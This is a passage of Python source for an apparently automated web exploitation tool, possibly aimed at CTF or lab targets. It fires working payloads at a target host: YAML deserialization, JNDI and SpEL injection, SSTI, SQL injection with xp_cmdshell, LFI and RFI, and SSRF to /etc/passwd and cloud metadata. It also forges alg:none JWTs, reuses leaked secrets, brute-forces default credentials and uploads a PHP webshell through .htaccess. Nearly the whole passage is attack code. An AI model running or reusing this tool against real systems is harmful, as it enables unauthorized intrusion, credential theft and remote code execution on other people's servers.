                    code, body = http_get(url)
                    if code == 200 and _is_rce_confirmed(body):
                        log.info(f'    [RCE] {ptype} on {ep}?{param}= -> uid detected!')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, True, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                        found_rce = True
                        break
                if found_rce:
                    break


# -------------------------------------------------------------------
#  TECHNIQUE 2: YAML deserialization
#  Covers ARES-0001 variants
# -------------------------------------------------------------------

def _technique_yaml_deser(base: str, endpoints: dict, vulns: list):
    """YAML deserialization with !!python/object/apply AND !!python/object/new:"""
    log.info('  [T2-YAML] Testing YAML deserialization...')

    yaml_endpoints = ['/config', '/api/import', '/api/config', '/import',
                      '/export', '/api/data', '/api/load']
    yaml_params = ['data', 'config', 'yaml', 'input', 'import', 'payload']
    yaml_payloads = [
        ('!!python/object/apply:subprocess.check_output [["id"]]',
         'yaml_apply', 'ARES-0001'),
        ('!!python/object/new:subprocess.check_output [["id"]]',
         'yaml_new', 'ARES-0001'),
        ('!!python/object/apply:os.popen ["id"]',
         'yaml_popen', 'ARES-0001'),
        ('!!python/object/apply:subprocess.check_output\nargs: [["id"]]',
         'yaml_multiline', 'ARES-0001'),
    ]

    for ep in yaml_endpoints:
        for param in yaml_params:
            for payload, ptype, tid in yaml_payloads:
                STATE['techniques_tried'] += 1
                # Try as GET param
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200 and _is_rce_confirmed(body):
                    log.info(f'    [RCE] {ptype} on {ep}?{param}=')
                    _record_vuln(vulns, url, f'{base}{ep}', param,
                                 payload, ptype, body, True, technique_id=tid)
                    STATE['techniques_succeeded'] += 1
                    return

                # Try as POST body
                post_url = f'{base}{ep}'
                code, body = http_post(post_url, data=payload,
                                       content_type='application/x-yaml')
                if code == 200 and _is_rce_confirmed(body):
                    log.info(f'    [RCE] {ptype} POST on {ep}')
                    _record_vuln(vulns, post_url, post_url, 'body',
                                 payload, ptype, body, True, technique_id=tid)
                    STATE['techniques_succeeded'] += 1
                    return


# -------------------------------------------------------------------
#  TECHNIQUE 3: Expression injection -- ${runtime}, ${jndi:ldap://...}
#  Covers ARES-0011, ARES-0012
# -------------------------------------------------------------------

def _technique_expression_injection(base: str, endpoints: dict, vulns: list):
    """Expression injection: runtime eval, JNDI/Log4j, SpEL."""
    log.info('  [T3-EXPR] Testing expression injection...')

    expr_endpoints = ['/api/eval', '/api/log', '/eval', '/debug/eval',
                      '/api/render', '/api/exec', '/api/config']
    expr_params = ['expr', 'expression', 'code', 'eval', 'cmd', 'input',
                   'query', 'template', 'data']
    expr_payloads = [
        ('${runtime}', 'expr_runtime', 'ARES-0011'),
        ('${jndi:ldap://127.0.0.1/a}', 'expr_jndi_ldap', 'ARES-0012'),
        ('${jndi:rmi://127.0.0.1/a}', 'expr_jndi_rmi', 'ARES-0012'),
        ('Runtime.getRuntime().exec("id")', 'expr_java_exec', 'ARES-0011'),
        ('T(java.lang.Runtime).getRuntime().exec("id")', 'expr_spel', 'ARES-0013'),
        ('${7*7}', 'expr_eval_basic', 'ARES-0011'),
        ('#{7*7}', 'expr_spel_basic', 'ARES-0013'),
    ]

    for ep in expr_endpoints:
        for param in expr_params:
            for payload, ptype, tid in expr_payloads:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200 and (_is_rce_confirmed(body) or '49' in body or 'Runtime' in body):
                    is_rce = _is_rce_confirmed(body)
                    log.info(f'    [{"RCE" if is_rce else "EVAL"}] {ptype} on {ep}?{param}=')
                    _record_vuln(vulns, url, f'{base}{ep}', param,
                                 payload, ptype, body, is_rce, technique_id=tid)
                    STATE['techniques_succeeded'] += 1
                    if is_rce:
                        return

        # Also try JNDI via User-Agent header (ARES-0012 Log4j style)
        for jndi_payload in ['${jndi:ldap://127.0.0.1/a}', '${jndi:rmi://127.0.0.1/a}']:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}'
            code, body = http_get(url, extra_headers={'User-Agent': jndi_payload})
            if code == 200 and _is_rce_confirmed(body):
                log.info(f'    [RCE] jndi_header on {ep} via User-Agent')
                _record_vuln(vulns, url, url, 'User-Agent',
                             jndi_payload, 'log4j_jndi_header', body, True,
                             technique_id='ARES-0012')
                STATE['techniques_succeeded'] += 1
                return

    # SpEL injection via spring.cloud.function.routing-expression header (ARES-0013)
    spel_endpoints = ['/api/config', '/api/eval', '/functionRouter', '/']
    spel_payload = 'T(java.lang.Runtime).getRuntime().exec("id")'
    for ep in spel_endpoints:
        STATE['techniques_tried'] += 1
        url = f'{base}{ep}'
        code, body = http_get(url, extra_headers={
            'spring.cloud.function.routing-expression': spel_payload
        })
        if code == 200 and _is_rce_confirmed(body):
            log.info(f'    [RCE] SpEL routing header on {ep}')
            _record_vuln(vulns, url, url, 'routing-expression',
                         spel_payload, 'spel_routing_header', body, True,
                         technique_id='ARES-0013')
            STATE['techniques_succeeded'] += 1
            return


# -------------------------------------------------------------------
#  TECHNIQUE 4: Auth bypass -- headers, cookies, GET params
#  Covers ARES-0002, ARES-0003
# -------------------------------------------------------------------

def _technique_auth_bypass(base: str, endpoints: dict, vulns: list):
    """Auth bypass via spoofed headers, cookies, and GET params."""
    log.info('  [T4-AUTH] Testing auth bypass techniques...')

    auth_endpoints = ['/admin', '/admin/', '/api/admin', '/manage',
                      '/console', '/internal', '/dashboard',
                      '/admin/cmd', '/admin/exec']

    # Header-based bypasses
    header_sets = [
        {'X-Forwarded-For': '127.0.0.1'},
        {'X-Forwarded-For': '127.0.0.1', 'X-Admin': 'true'},
        {'X-Forwarded-For': '127.0.0.1', 'X-Role': 'admin'},
        {'X-Real-IP': '127.0.0.1'},
        {'X-Originating-IP': '127.0.0.1'},
        {'X-Admin': 'true', 'X-Role': 'admin'},
        {'Cookie': 'role=admin'},
        {'Cookie': 'role=admin; session=1; is_admin=1'},
        {'Authorization': 'Bearer admin'},
    ]

    for ep in auth_endpoints:
        # Test without bypass first to get baseline
        STATE['techniques_tried'] += 1
        baseline_code, _ = http_get(f'{base}{ep}')

        for hdrs in header_sets:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}'
            code, body = http_get(url, extra_headers=hdrs)

            # Bypass detected: was 403/401 now 200, or body has admin markers
            if (code == 200 and baseline_code in (403, 401)) or \
               (code == 200 and ('admin' in body.lower() or 'dashboard' in body.lower())):
                bypass_desc = ', '.join(f'{k}: {v}' for k, v in hdrs.items())
                log.info(f'    [BYPASS] Auth bypass on {ep} with {bypass_desc}')
                _record_vuln(vulns, url, url, 'headers',
                             bypass_desc, 'auth_bypass_header', body, False,
                             chain=f'auth_bypass -> {ep}', technique_id='ARES-0002')
                STATE['techniques_succeeded'] += 1

                # Now try CMDi on the bypassed admin panel (ARES-0003 chain)
                for cmd_param in ['cmd', 'command', 'exec', 'run']:
                    STATE['techniques_tried'] += 1
                    cmd_url = f'{base}{ep}?{cmd_param}=id'
                    code2, body2 = http_get(cmd_url, extra_headers=hdrs)
                    if code2 == 200 and _is_rce_confirmed(body2):
                        log.info(f'    [RCE] Auth bypass + CMDi chain: {ep}?{cmd_param}=id')
                        _record_vuln(vulns, cmd_url, f'{base}{ep}', cmd_param,
                                     f'id (with {bypass_desc})', 'auth_bypass_cmdi',
                                     body2, True,
                                     chain=f'auth_bypass -> admin -> cmdi',
                                     technique_id='ARES-0003')
                        STATE['techniques_succeeded'] += 1
                        return
                break  # Found bypass, no need to try more header sets

        # GET param bypasses
        for param_bypass in ['?role=admin', '?admin=true', '?debug=true',
                             '?is_admin=1', '?bypass=1']:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}{param_bypass}'
            code, body = http_get(url)
            if code == 200 and baseline_code in (403, 401):
                log.info(f'    [BYPASS] Auth bypass via GET param: {ep}{param_bypass}')
                _record_vuln(vulns, url, f'{base}{ep}', 'query',
                             param_bypass, 'auth_bypass_param', body, False,
                             technique_id='ARES-0002')
                STATE['techniques_succeeded'] += 1
                break


# -------------------------------------------------------------------
#  TECHNIQUE 5: Token cracking -- leak tokens from status endpoints
#  Covers ARES-0008
# -------------------------------------------------------------------

def _technique_token_cracking(base: str, endpoints: dict, vulns: list):
    """Read status endpoints for leaked tokens/secrets, compute auth tokens."""
    log.info('  [T5-TOKEN] Scanning for leaked tokens and secrets...')

    token_endpoints = ['/api/status', '/status', '/api/health', '/health',
                       '/api/info', '/info', '/debug', '/api/debug',
                       '/env', '/api/env', '/.env', '/config',
                       '/api/config', '/actuator', '/actuator/env']

    leaked_tokens = []
    leaked_secrets = []

    for ep in token_endpoints:
        STATE['techniques_tried'] += 1
        url = f'{base}{ep}'
        code, body = http_get(url)
        if code != 200:
            continue

        # Look for JWT tokens
        jwt_matches = re.findall(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*', body)
        for jwt in jwt_matches:
            log.info(f'    [LEAK] JWT token found on {ep}: {jwt[:40]}...')
            leaked_tokens.append(('jwt', jwt, ep))

        # Look for API keys, secrets, passwords
        secret_patterns = [
            (r'["\']?(?:api[_-]?key|secret|token|password|pass|pwd)["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-/.+=]{8,})',
             'secret'),
            (r'Bearer\s+([A-Za-z0-9_\-/.+=]{8,})', 'bearer_token'),
            (r'["\']?(?:SECRET_KEY|JWT_SECRET|API_KEY)["\']?\s*[:=]\s*["\']?([^\s"\']+)', 'env_secret'),
        ]
        for pattern, stype in secret_patterns:
            for match in re.findall(pattern, body, re.I):
                log.info(f'    [LEAK] {stype} found on {ep}: {match[:30]}...')
                leaked_secrets.append((stype, match, ep))

    # Try JWT alg:none bypass (ARES-0008)
    if leaked_tokens or True:  # Always try alg:none
        log.info('    [JWT] Attempting alg:none bypass...')
        # Craft alg:none JWT
        header_b64 = base64.urlsafe_b64encode(
            json.dumps({"alg": "none", "typ": "JWT"}).encode()
        ).decode().rstrip('=')
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps({"sub": "admin", "role": "admin", "admin": True}).encode()
        ).decode().rstrip('=')
        forged_jwt = f'{header_b64}.{payload_b64}.'

        jwt_endpoints = ['/api/admin', '/admin', '/api/exec', '/api/eval']
        for ep in jwt_endpoints:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}?token={forged_jwt}'
            code, body = http_get(url, extra_headers={
                'Authorization': f'Bearer {forged_jwt}'
            })
            if code == 200 and ('admin' in body.lower() or 'access' in body.lower()
                                or _is_rce_confirmed(body)):
                is_rce = _is_rce_confirmed(body)
                log.info(f'    [{"RCE" if is_rce else "BYPASS"}] JWT alg:none on {ep}')
                _record_vuln(vulns, url, f'{base}{ep}', 'token',
                             'JWT alg:none', 'jwt_alg_none', body, is_rce,
                             technique_id='ARES-0008')
                STATE['techniques_succeeded'] += 1

    # Use leaked secrets to authenticate
    for stype, secret, source in leaked_secrets:
        auth_endpoints = ['/api/admin', '/admin', '/api/exec']
        for ep in auth_endpoints:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}'
            code, body = http_get(url, extra_headers={
                'Authorization': f'Bearer {secret}',
                'X-API-Key': secret,
            })
            if code == 200 and ('admin' in body.lower() or _is_rce_confirmed(body)):
                log.info(f'    [TOKEN] Leaked {stype} from {source} -> access on {ep}')
                _record_vuln(vulns, url, url, 'auth',
                             f'leaked {stype} from {source}', 'token_reuse',
                             body, _is_rce_confirmed(body),
                             technique_id='ARES-0008')
                STATE['techniques_succeeded'] += 1


# -------------------------------------------------------------------
#  TECHNIQUE 6: SSTI -- Server-side template injection
#  Covers ARES-0001 variants
# -------------------------------------------------------------------

def _technique_ssti(base: str, endpoints: dict, vulns: list):
    """SSTI with multiple template engine payloads."""
    log.info('  [T6-SSTI] Testing server-side template injection...')

    ssti_endpoints = ['/template', '/api/render', '/render', '/api/template',
                      '/eval', '/api/eval', '/preview', '/api/preview']
    ssti_params = ['template', 'tpl', 'input', 'content', 'data',
                   'page', 'render', 'text', 'code']
    ssti_payloads = [
        ("[% system('id'); %]", 'ssti_perl_system', 'ARES-0001'),
        ("{{7*7}}", 'ssti_jinja_basic', 'ARES-0001'),
        ("{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
         'ssti_jinja_rce', 'ARES-0001'),
        ("{{''.__class__.__mro__[1].__subclasses__()}}", 'ssti_python_subclass', 'ARES-0001'),
        ("${7*7}", 'ssti_freemarker', 'ARES-0001'),
        ("<%= system('id') %>", 'ssti_erb', 'ARES-0001'),
        ("#{7*7}", 'ssti_ruby', 'ARES-0001'),
        ("{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
         'ssti_jinja_builtins', 'ARES-0001'),
        ("{% import os %}{{os.popen('id').read()}}", 'ssti_mako', 'ARES-0001'),
    ]

    for ep in ssti_endpoints:
        for param in ssti_params:
            for payload, ptype, tid in ssti_payloads:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200:
                    if _is_rce_confirmed(body):
                        log.info(f'    [RCE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, True, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                        return
                    elif '49' in body:
                        log.info(f'    [EVAL] {ptype} on {ep}?{param}= (49 = 7*7)')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1

        # POST-based SSTI
        for payload, ptype, tid in ssti_payloads[:3]:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}'
            post_data = json.dumps({'template': payload, 'content': payload})
            code, body = http_post(url, data=post_data,
                                   content_type='application/json')
            if code == 200 and _is_rce_confirmed(body):
                log.info(f'    [RCE] {ptype} POST on {ep}')
                _record_vuln(vulns, url, url, 'body',
                             payload, ptype, body, True, technique_id=tid)
                STATE['techniques_succeeded'] += 1
                return


# -------------------------------------------------------------------
#  TECHNIQUE 7: Upload chain -- .htaccess + .inc webshell
#  Covers ARES-0010
# -------------------------------------------------------------------

def _technique_upload_chain(base: str, endpoints: dict, vulns: list):
    """Two-step upload: .htaccess to enable .inc, then upload .inc webshell."""
    log.info('  [T7-UPLOAD] Testing upload chain (.htaccess + .inc)...')

    upload_endpoints = ['/upload', '/api/upload', '/?action=upload',
                        '/files/upload', '/api/files']

    htaccess_content = 'AddType application/x-httpd-php .inc\n'
    webshell_content = '<?php echo shell_exec($_GET["cmd"]); ?>'

    for ep in upload_endpoints:
        url = f'{base}{ep}'

        # Step 1: Upload .htaccess
        STATE['techniques_tried'] += 1
        boundary = '----NEMESIS' + os.urandom(8).hex()
        htaccess_body = (
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; filename=".htaccess"\r\n'
            f'Content-Type: application/octet-stream\r\n\r\n'
            f'{htaccess_content}\r\n'
            f'--{boundary}--\r\n'
        )
        code1, body1 = http_post(url, data=htaccess_body,
                                 content_type=f'multipart/form-data; boundary={boundary}')

        if code1 not in (200, 201):
            continue

        log.info(f'    [UPLOAD] .htaccess uploaded to {ep}')

        # Step 2: Upload .inc webshell
        STATE['techniques_tried'] += 1
        boundary2 = '----NEMESIS' + os.urandom(8).hex()
        webshell_body = (
            f'--{boundary2}\r\n'
            f'Content-Disposition: form-data; name="file"; filename="shell.inc"\r\n'
            f'Content-Type: application/octet-stream\r\n\r\n'
            f'{webshell_content}\r\n'
            f'--{boundary2}--\r\n'
        )
        code2, body2 = http_post(url, data=webshell_body,
                                 content_type=f'multipart/form-data; boundary={boundary2}')

        if code2 not in (200, 201):
            continue

        log.info(f'    [UPLOAD] shell.inc uploaded to {ep}')

        # Step 3: Try to execute the webshell
        STATE['techniques_tried'] += 1
        shell_paths = ['/uploads/shell.inc', '/files/shell.inc',
                       '/upload/shell.inc', '/shell.inc']
        for shell_path in shell_paths:
            shell_url = f'{base}{shell_path}?cmd=id'
            code3, body3 = http_get(shell_url)
            if code3 == 200 and _is_rce_confirmed(body3):
                log.info(f'    [RCE] Upload chain RCE at {shell_path}')
                _record_vuln(vulns, shell_url, f'{base}{shell_path}', 'cmd',
                             '.htaccess + .inc webshell', 'upload_chain_rce',
                             body3, True,
                             chain='htaccess_upload -> inc_webshell -> RCE',
                             technique_id='ARES-0010')
                STATE['techniques_succeeded'] += 1
                return


# -------------------------------------------------------------------
#  TECHNIQUE 8: SSRF -- file:///etc/passwd
#  Covers ARES-0004, ARES-0007
# -------------------------------------------------------------------

def _technique_ssrf(base: str, endpoints: dict, vulns: list):
    """SSRF with file:// and http:// protocols for local file read and pivoting."""
    log.info('  [T8-SSRF] Testing SSRF techniques...')

    ssrf_endpoints = ['/api/proxy', '/api/data.php', '/api/files',
                      '/download', '/import', '/api/fetch', '/fetch',
                      '/api/url', '/proxy']
    ssrf_params = ['url', 'target', 'path', 'file', 'fetch', 'src',
                   'dest', 'uri', 'redirect']
    ssrf_payloads = [
        ('file:///etc/passwd', 'ssrf_file_passwd', 'ARES-0004'),
        ('file:///etc/hostname', 'ssrf_file_hostname', 'ARES-0004'),
        ('file:///flag.txt', 'ssrf_file_flag', 'ARES-0004'),
        ('file:///app/flag.txt', 'ssrf_file_app_flag', 'ARES-0004'),
        ('file:///proc/self/environ', 'ssrf_proc_environ', 'ARES-0007'),
        ('http://127.0.0.1:9200/diag?cmd=id', 'ssrf_internal_rce', 'ARES-0007'),
        ('http://localhost:9200/debug/eval?code=id', 'ssrf_internal_eval', 'ARES-0007'),
        (f'http://{RED_HOST}:9200/diag?cmd=id', 'ssrf_self_rce', 'ARES-0007'),
        ('http://169.254.169.254/latest/meta-data/', 'ssrf_cloud_metadata', 'ARES-0007'),
    ]

    # Also try with action=fetch parameter style (ARES-0004)
    fetch_urls = [f'{base}/api/data.php?action=fetch']

    for ep in ssrf_endpoints:
        for param in ssrf_params:
            for payload, ptype, tid in ssrf_payloads:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200 and len(body.strip()) > 5:
                    if _is_rce_confirmed(body):
                        log.info(f'    [RCE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, True, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                        return
                    elif _is_file_read(body) or 'flag' in body.lower():
                        log.info(f'    [FILE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1

    # SSRF chaining: use SSRF to reach internal endpoints for RCE
    for ep in ssrf_endpoints:
        for param in ['url', 'target', 'path']:
            internal_rce_targets = [
                f'http://127.0.0.1:{RED_PORT}/diag?cmd=id',
                f'http://localhost:{RED_PORT}/debug/eval?code=__import__("os").popen("id").read()',
                f'http://127.0.0.1:{RED_PORT}/config?data=!!python/object/apply:subprocess.check_output%20[["id"]]',
            ]
            for target in internal_rce_targets:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(target)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200 and _is_rce_confirmed(body):
                    log.info(f'    [RCE] SSRF chain RCE via {ep} -> internal')
                    _record_vuln(vulns, url, f'{base}{ep}', param,
                                 target, 'ssrf_chain_rce', body, True,
                                 chain=f'SSRF via {ep} -> internal RCE',
                                 technique_id='ARES-0007')
                    STATE['techniques_succeeded'] += 1
                    return


# -------------------------------------------------------------------
#  TECHNIQUE 9: LFI -- path traversal with filter bypasses
#  Covers ARES-0004 variants
# -------------------------------------------------------------------

def _technique_lfi(base: str, endpoints: dict, vulns: list):
    """LFI with multiple traversal bypass variants."""
    log.info('  [T9-LFI] Testing local file inclusion...')

    lfi_endpoints = ['/backup', '/api/files', '/download', '/api/proxy',
                     '/file', '/read', '/view', '/api/read', '/api/download']
    lfi_params = ['file', 'path', 'name', 'input', 'page', 'f',
                  'doc', 'backup', 'src']
    lfi_payloads = [
        ('....//....//....//etc/passwd', 'lfi_double_dot', 'ARES-0004'),
        ('..%252f..%252f..%252fetc/passwd', 'lfi_double_encode', 'ARES-0004'),
        ('....//....//....//flag.txt', 'lfi_flag', 'ARES-0004'),
        ('../../../etc/passwd', 'lfi_basic', 'ARES-0004'),
        ('..%2f..%2f..%2fetc/passwd', 'lfi_url_encode', 'ARES-0004'),
        ('/etc/passwd', 'lfi_absolute', 'ARES-0004'),
        ('/flag.txt', 'lfi_flag_absolute', 'ARES-0004'),
        ('....//....//....//proc/self/environ', 'lfi_proc', 'ARES-0004'),
        ('%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd', 'lfi_full_encode', 'ARES-0004'),
        ('..\\..\\..\\etc/passwd', 'lfi_backslash', 'ARES-0004'),
    ]

    for ep in lfi_endpoints:
        for param in lfi_params:
            for payload, ptype, tid in lfi_payloads:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200 and len(body.strip()) > 10:
                    if _is_file_read(body):
                        log.info(f'    [FILE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                    elif 'flag' in body.lower() or 'FLAG' in body:
                        log.info(f'    [FLAG] {ptype} on {ep}?{param}= -> flag content!')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                    elif _is_rce_confirmed(body):
                        log.info(f'    [RCE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, True, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                        return


# -------------------------------------------------------------------
#  TECHNIQUE 10: SQLi -- error-based + UNION
#  Covers ARES-0006
# -------------------------------------------------------------------

def _technique_sqli(base: str, endpoints: dict, vulns: list):
    """SQL injection with error-based and UNION-based techniques."""
    log.info('  [T10-SQLI] Testing SQL injection...')

    sqli_endpoints = ['/search.php', '/api/search', '/search', '/api/query',
                      '/api/data', '/users', '/api/users', '/login']
    sqli_params = ['q', 'query', 'search', 'id', 'user', 'username',
                   'name', 'keyword', 'term']
    sqli_payloads = [
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,'NEMESIS_RCE'))--", 'sqli_extractvalue', 'ARES-0006'),
        ("' UNION SELECT 1,2,3,user(),5--", 'sqli_union', 'ARES-0006'),
        ("' OR '1'='1", 'sqli_or_bypass', 'ARES-0006'),
        ("1' ORDER BY 10--", 'sqli_order_probe', 'ARES-0006'),
        ("' UNION SELECT null,load_file('/etc/passwd'),null--", 'sqli_load_file', 'ARES-0006'),
        ("'; EXEC xp_cmdshell('id');--", 'sqli_xp_cmdshell', 'ARES-0006'),
        ("' UNION SELECT null,sys_exec('id'),null--", 'sqli_sys_exec', 'ARES-0006'),
    ]

    for ep in sqli_endpoints:
        for param in sqli_params:
            for payload, ptype, tid in sqli_payloads:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200:
                    if _is_rce_confirmed(body):
                        log.info(f'    [RCE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, True, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                        return
                    elif 'NEMESIS_RCE' in body or 'root@' in body:
                        log.info(f'    [SQLI] {ptype} confirmed on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                    elif _is_file_read(body):
                        log.info(f'    [FILE] {ptype} file read on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1


# -------------------------------------------------------------------
#  TECHNIQUE 11: RFI -- Remote file inclusion
#  Covers ARES-0009
# -------------------------------------------------------------------

def _technique_rfi(base: str, endpoints: dict, vulns: list):
    """Remote file inclusion via http:// in include parameters."""
    log.info('  [T11-RFI] Testing remote file inclusion...')

    rfi_endpoints = ['/', '/?action=files', '/index.php', '/page.php',
                     '/include.php', '/api/include', '/api/load']
    rfi_params = ['f', 'file', 'page', 'include', 'path', 'src',
                  'load', 'template', 'module']
    # Use benign external URL that would return PHP code in real scenario
    rfi_payloads = [
        ('http://127.0.0.1/shell.txt', 'rfi_local_http', 'ARES-0009'),
        ('data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==',
         'rfi_data_wrapper', 'ARES-0009'),
        ('php://input', 'rfi_php_input', 'ARES-0009'),
        ('php://filter/convert.base64-encode/resource=/etc/passwd',
         'rfi_php_filter', 'ARES-0009'),
        ('expect://id', 'rfi_expect', 'ARES-0009'),
    ]

    for ep in rfi_endpoints:
        for param in rfi_params:
            for payload, ptype, tid in rfi_payloads:
                STATE['techniques_tried'] += 1
                enc = urllib.parse.quote(payload)
                url = f'{base}{ep}&{param}={enc}' if '?' in ep else f'{base}{ep}?{param}={enc}'
                code, body = http_get(url)
                if code == 200 and len(body.strip()) > 10:
                    if _is_rce_confirmed(body):
                        log.info(f'    [RCE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, True, technique_id=tid)
                        STATE['techniques_succeeded'] += 1
                        return
                    elif _is_file_read(body) or 'cm9vd' in body:  # base64 of 'root'
                        log.info(f'    [FILE] {ptype} on {ep}?{param}=')
                        _record_vuln(vulns, url, f'{base}{ep}', param,
                                     payload, ptype, body, False, technique_id=tid)
                        STATE['techniques_succeeded'] += 1

    # POST-based RFI with php://input
    for ep in rfi_endpoints:
        STATE['techniques_tried'] += 1
        url = f'{base}{ep}' if '?' not in ep else f'{base}{ep}'
        code, body = http_post(url, data='<?php system("id"); ?>',
                               content_type='application/x-httpd-php')
        if code == 200 and _is_rce_confirmed(body):
            log.info(f'    [RCE] RFI php://input POST on {ep}')
            _record_vuln(vulns, url, url, 'body',
                         'php://input POST', 'rfi_input_post', body, True,
                         technique_id='ARES-0009')
            STATE['techniques_succeeded'] += 1
            return


# -------------------------------------------------------------------
#  TECHNIQUE 12: Default credentials
#  Covers ARES-0014
# -------------------------------------------------------------------

def _technique_default_creds(base: str, endpoints: dict, vulns: list):
    """Test for default/weak credentials on login endpoints."""
    log.info('  [T12-CREDS] Testing default credentials...')

    cred_pairs = [
        ('admin', 'admin'),
        ('admin', 'password'),
        ('admin', 'admin123'),
        ('root', 'root'),
        ('root', 'toor'),
        ('admin', ''),
        ('test', 'test'),
    ]

    login_endpoints = ['/wp-login.php', '/login', '/api/login',
                       '/admin/login', '/auth', '/api/auth',
                       '/signin', '/api/signin']

    for ep in login_endpoints:
        for username, password in cred_pairs:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}'
            post_data = urllib.parse.urlencode({
                'log': username, 'pwd': password,
                'username': username, 'password': password,
            })
            code, body = http_post(url, data=post_data,
                                   content_type='application/x-www-form-urlencoded')
            if code == 200 and ('dashboard' in body.lower() or 'welcome' in body.lower()
                                or 'admin' in body.lower()):
                log.info(f'    [CREDS] Default creds {username}:{password} on {ep}')
                _record_vuln(vulns, url, url, 'login',
                             f'{username}:{password}', 'default_creds', body, False,
                             technique_id='ARES-0014')
                STATE['techniques_succeeded'] += 1
                break

            # Also try as GET params
            STATE['techniques_tried'] += 1
            url2 = f'{base}{ep}?username={username}&password={password}'
            code2, body2 = http_get(url2)
            if code2 == 200 and ('dashboard' in body2.lower() or 'welcome' in body2.lower()):
                log.info(f'    [CREDS] Default creds GET {username}:{password} on {ep}')
                _record_vuln(vulns, url2, f'{base}{ep}', 'login',
                             f'{username}:{password}', 'default_creds_get', body2, False,
                             technique_id='ARES-0014')
                STATE['techniques_succeeded'] += 1
                break


# -------------------------------------------------------------------
#  TECHNIQUE 13: Direct file access
#  Covers ARES-0005
# -------------------------------------------------------------------

def _technique_direct_access(base: str, endpoints: dict, vulns: list):
    """Direct access to sensitive files in webroot."""
    log.info('  [T13-DIRECT] Testing direct file access...')

    sensitive_files = [
        '/flag.txt', '/.env', '/config.php', '/wp-config.php',
        '/.git/config', '/.htpasswd', '/backup.sql', '/dump.sql',
        '/phpinfo.php', '/info.php', '/server-status', '/server-info',
        '/robots.txt', '/sitemap.xml', '/.DS_Store', '/web.config',
        '/crossdomain.xml', '/.well-known/security.txt',
        '/api/flag', '/secret', '/api/secret',
    ]

    for filepath in sensitive_files:
        STATE['techniques_tried'] += 1
        url = f'{base}{filepath}'
        code, body = http_get(url)
        if code == 200 and len(body.strip()) > 0:
            is_flag = 'flag' in filepath.lower()
            has_secrets = any(x in body.lower() for x in ['password', 'secret', 'key=', 'token'])
            if _is_file_read(body) or is_flag or has_secrets or _is_rce_confirmed(body):
                log.info(f'    [DIRECT] Sensitive file at {filepath} ({len(body)}b)')
                _record_vuln(vulns, url, url, 'direct',
                             filepath, 'direct_access', body, False,
                             technique_id='ARES-0005')
                STATE['techniques_succeeded'] += 1


# -------------------------------------------------------------------
#  TECHNIQUE 14: SpEL injection via header
#  (Additional coverage for ARES-0013 beyond technique 3)
# -------------------------------------------------------------------

def _technique_spel_header(base: str, endpoints: dict, vulns: list):
    """Spring Cloud Function SpEL injection via routing-expression header."""
    log.info('  [T14-SPEL] Testing SpEL header injection...')

    spel_payloads = [
        'T(java.lang.Runtime).getRuntime().exec("id")',
